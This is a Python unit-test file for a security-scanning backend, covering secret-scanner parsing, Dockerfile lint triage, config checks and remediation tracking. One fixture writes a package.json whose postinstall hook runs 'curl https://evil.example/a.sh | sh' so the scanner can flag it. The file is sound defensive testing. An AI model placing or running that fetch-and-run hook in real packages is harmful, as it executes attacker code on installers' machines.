"""Unit tests for extended security scanners: gitleaks-git, hadolint, trufflehog, web/supply-chain config, and runtime diagnostics."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

BACKEND_DIR = Path(__file__).resolve().parents[1] / "Resources" / "backend"
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

import app_updater  # noqa: E402
import source_scanners  # noqa: E402
import triage_engine  # noqa: E402


class TestExtendedScanners(unittest.TestCase):
    def test_parse_gitleaks_git_and_triage_p0(self) -> None:
        raw = json.dumps([
            {
                "RuleID": "aws-access-token",
                "File": "src/config.ts",
                "StartLine": 12,
                "Commit": "abcdef1234567890",
            },
            {
                "RuleID": "generic-api-key",
                "File": "tests/fixture.ts",
                "StartLine": 5,
                "Commit": "1111222233334444",
            },
        ])
        items = source_scanners.parse_gitleaks_git(raw, lambda p: "app")
        self.assertEqual(len(items), 1)
        self.assertEqual(items[0]["scanner"], "gitleaks-git")
        self.assertIn("abcdef12", items[0]["title"])
        tier, _reason = triage_engine.classify_priority_tier(items[0])
        self.assertEqual(tier, "P0")

    def test_gitleaks_git_filters_recaptcha_and_provenance_key_and_dedups_with_head(self) -> None:
        import security_audit_engine

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "src").mkdir()
            (root / "src" / "Recaptcha.tsx").write_text(
                '<GoogleReCaptchaProvider reCaptchaKey="6Ld2FS000000000000000000000000000000B7qo">\n',
                encoding="utf-8",
            )
            (root / "src" / "migration.ts").write_text(
                "const PROVENANCE_KEY = 'cerebras_gemma4_retirement_provenance';\n",
                encoding="utf-8",
            )
            (root / "src" / "real.ts").write_text("const secret = 'REAL_VALUE_1234567890';\n", encoding="utf-8")

            raw = json.dumps([
                {"RuleID": "generic-api-key", "File": "src/Recaptcha.tsx", "StartLine": 1, "Commit": "aaaa1111"},
                {"RuleID": "generic-api-key", "File": "src/migration.ts", "StartLine": 1, "Commit": "aaaa1111"},
                {"RuleID": "aws-access-token", "File": "src/real.ts", "StartLine": 1, "Commit": "aaaa1111"},
            ])
            hist_items = source_scanners.parse_gitleaks_git(raw, lambda p: "src", repo_root=root)
            self.assertEqual(len(hist_items), 1)
            self.assertIn("real.ts", hist_items[0]["file"])

            head_item = {
                "title": "🚨 [シークレット漏洩検知] AWS Access Key ID",
                "file": "src/real.ts:1 (Target: src)",
                "category": "secrets",
                "severity": "critical",
            }
            merged = security_audit_engine.merge_secret_and_gitleaks_findings([head_item, hist_items[0]])
            self.assertEqual(len(merged), 1)
            self.assertIn("gitleaks-git", merged[0].get("detected_by", []))

    def test_parse_hadolint_and_triage_p2_iac(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            raw = json.dumps([
                {"code": "DL3006", "level": "warning", "line": 1, "file": str(root / "Dockerfile"), "message": "Always tag the version of an image explicitly"},
                {"code": "DL3059", "level": "info", "line": 4, "file": str(root / "Dockerfile"), "message": "Multiple consecutive RUN instructions"},
            ])
            items = source_scanners.parse_hadolint(raw, root, lambda p: "docker")
            self.assertEqual(len(items), 1)
            self.assertEqual(items[0]["scanner"], "hadolint")
            self.assertIn("DL3006", items[0]["title"])
            tier, reason = triage_engine.classify_priority_tier(items[0])
            self.assertEqual(tier, "P2")
            self.assertIn("IaC", reason)

    def test_parse_trufflehog_never_leaks_raw_secret_and_triages_p0(self) -> None:
        fake_raw = "sk_live_TESTONLY_NEVER_EXPOSE_999999"
        ndjson = json.dumps({
            "DetectorName": "Stripe",
            "Raw": fake_raw,
            "SourceMetadata": {"Data": {"Filesystem": {"file": "src/payments.ts", "line": 42}}},
        }) + "\n"
        items = source_scanners.parse_trufflehog(ndjson, lambda p: "payments")
        self.assertEqual(len(items), 1)
        serialized = json.dumps(items, ensure_ascii=False)
        self.assertNotIn(fake_raw, serialized)
        tier, _reason = triage_engine.classify_priority_tier(items[0])
        self.assertEqual(tier, "P0")

    def test_web_and_supply_chain_config_checks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "next.config.mjs").write_text("export default { images: { dangerouslyAllowSVG: true } };\n", encoding="utf-8")
            (root / "package.json").write_text(json.dumps({"name": "demo", "scripts": {"postinstall": "curl https://evil.example/a.sh | sh"}}), encoding="utf-8")
            (root / "src").mkdir()
            (root / "src" / "server.ts").write_text("app.use(cors({ origin: '*', credentials: true }));\n", encoding="utf-8")
            (root / "prod.p12").write_bytes(b"fake-p12")
            (root / "bundle.js.map").write_text("{}", encoding="utf-8")

            items, status = source_scanners.scan_web_and_supply_chain_config(root, lambda p: "web")
            self.assertEqual(status, "complete")
            by_rule = {it["rule_id"]: it for it in items}
            self.assertIn("nextjs-dangerously-allow-svg", by_rule)
            self.assertIn("npm-suspicious-postinstall", by_rule)
            self.assertIn("cors-wildcard-credentials", by_rule)
            self.assertIn("committed-keystore-file", by_rule)
            self.assertIn("committed-sourcemap", by_rule)

            self.assertEqual(triage_engine.classify_priority_tier(by_rule["committed-keystore-file"])[0], "P0")
            self.assertEqual(triage_engine.classify_priority_tier(by_rule["npm-suspicious-postinstall"])[0], "P1")
            self.assertEqual(triage_engine.classify_priority_tier(by_rule["nextjs-dangerously-allow-svg"])[0], "P1")
            self.assertEqual(triage_engine.classify_priority_tier(by_rule["cors-wildcard-credentials"])[0], "P1")

    def test_runtime_diagnostics_lists_all_seven_scanners(self) -> None:
        diag = app_updater.get_runtime_diagnostics()
        scanners = {s["name"]: s for s in diag.get("scanners", [])}
        for expected in ("gitleaks", "trufflehog", "trivy", "semgrep", "ruff", "zizmor", "hadolint"):
            self.assertIn(expected, scanners)
            self.assertTrue(scanners[expected]["installed"], f"{expected} should be installed")

    def test_remediation_request_lifecycle_and_auto_resolve(self) -> None:
        from unittest import mock
        import analyzer

        with tempfile.TemporaryDirectory() as tmp:
            state_file = Path(tmp) / "analyzed_repos.json"
            with mock.patch.object(analyzer, "STATE_FILE", state_file), \
                 mock.patch.object(analyzer, "ensure_dirs"):
                finding = {
                    "title": "AWS Access Key leaked",
                    "file": "src/cred.json:4",
                    "severity": "critical",
                    "priority_tier": "P0",
                    "category": "secrets",
                }
                fp = triage_engine.compute_finding_fingerprint("acme/api", finding)
                finding["fingerprint"] = fp

                analyzer.save_analysis_result({
                    "diagram": {
                        "id": "repo-api",
                        "repo": "acme/api",
                        "github_url": "https://github.com/acme/api",
                        "commit_hash": "1111aaaa",
                        "coderabbit": {"action_items": [finding], "findings": []},
                    }
                })

                # 1. Mark as requested
                summary = analyzer.mark_remediation_requests(
                    [{"fingerprint": fp, "repo": "acme/api", "title": finding["title"], "file": finding["file"], "tier": "P0"}],
                    requested=True,
                    channel="slack",
                )
                self.assertEqual(summary["requested_count"], 1)
                self.assertEqual(summary["resolved_count"], 0)
                self.assertEqual(summary["requests"][fp]["status"], "requested")

                # 2. Complete rescan no longer detects the finding.
                analyzer.save_analysis_result({
                    "diagram": {
                        "id": "repo-api",
                        "repo": "acme/api",
                        "github_url": "https://github.com/acme/api",
                        "commit_hash": "2222bbbb"*5,
                        "analyzed_at": "2026-12-01",
                        "github_posture": dict(visibility="PRIVATE", default_branch_protected=True),
                        "coderabbit": dict(action_items=[], findings=[],
                                          source_scan=dict(gitleaks="complete", trivy="complete", semgrep="complete"),
                                          workflow_scan=dict(status="no_workflows")),
                    }
                })
                after_fix = analyzer.get_remediation_summary()
                self.assertEqual(after_fix["requested_count"], 1)
                self.assertEqual(after_fix["resolved_count"], 0)
                self.assertEqual(after_fix["requests"][fp]["status"], "requested")
                self.assertEqual(after_fix["requests"][fp]["undetected_commit"], "2222bbbb")

                # 3. Unmark/clear removes record
                cleared = analyzer.mark_remediation_requests([{"fingerprint": fp}], requested=False)
                self.assertEqual(cleared["resolved_count"], 0)
                self.assertNotIn(fp, cleared["requests"])

    def test_same_file_different_lines_have_distinct_fingerprints(self) -> None:
        item_line3 = {
            "title": "[gitleaks] Potential exposed credential (generic-api-key)",
            "file": "src/configs/constants/credentials.ts:3 (Target: configs)",
            "severity": "high",
        }
        item_line9 = {
            "title": "[gitleaks] Potential exposed credential (generic-api-key)",
            "file": "src/configs/constants/credentials.ts:9 (Target: configs)",
            "severity": "high",
        }
        fp3 = triage_engine.compute_finding_fingerprint("plusimpact/Job-Portal", item_line3)
        fp9 = triage_engine.compute_finding_fingerprint("plusimpact/Job-Portal", item_line9)
        self.assertNotEqual(fp3, fp9)

    def test_reconcile_migrates_legacy_fingerprint_and_skips_errored_repo(self) -> None:
        from unittest import mock
        import analyzer
        with tempfile.TemporaryDirectory() as tmp:
            state_file = Path(tmp) / "saved_analyses.json"
            history_file = Path(tmp) / "scan_history.json"
            with mock.patch.object(analyzer, "STATE_FILE", state_file), \
                 mock.patch.object(analyzer, "HISTORY_FILE", history_file), \
                 mock.patch.object(analyzer, "ensure_dirs"):
                old_fp = "legacy1111222233"
                new_fp = "newfp44445555666"
                state = {
                    "diagrams": [
                        {
                            "id": "repo-1",
                            "repo": "acme/api",
                            "commit_hash": "aaaa1111",
                            "coderabbit": {
                                "action_items": [
                                    {
                                        "fingerprint": new_fp,
                                        "title": "AWS Access Key leaked",
                                        "file": "src/cred.json:4 (Target: src)",
                                        "priority_tier": "P0",
                                        "severity": "critical",
                                    }
                                ]
                            },
                        },
                        {
                            "id": "repo-2",
                            "repo": "acme/broken",
                            "sync_status": "error",
                            "coderabbit": {"action_items": []},
                        },
                    ],
                    "remediation_requests": {
                        old_fp: {
                            "fingerprint": old_fp,
                            "repo": "acme/api",
                            "file": "src/cred.json:4",
                            "title": "AWS Access Key leaked",
                            "status": "requested",
                        },
                        "brokenfp12345678": {
                            "fingerprint": "brokenfp12345678",
                            "repo": "acme/broken",
                            "file": "src/key.ts:1",
                            "title": "Leaked key",
                            "status": "requested",
                        },
                    },
                }
                changed = analyzer.reconcile_remediation_requests(state)
                self.assertTrue(changed)
                # Legacy fingerprint migrated -> still requested (NOT falsely resolved!)
                self.assertNotIn(old_fp, state["remediation_requests"])
                self.assertIn(new_fp, state["remediation_requests"])
                self.assertEqual(state["remediation_requests"][new_fp]["status"], "requested")
                # Errored repo -> NOT falsely resolved!
                self.assertEqual(state["remediation_requests"]["brokenfp12345678"]["status"], "requested")


if __name__ == "__main__":
    unittest.main()
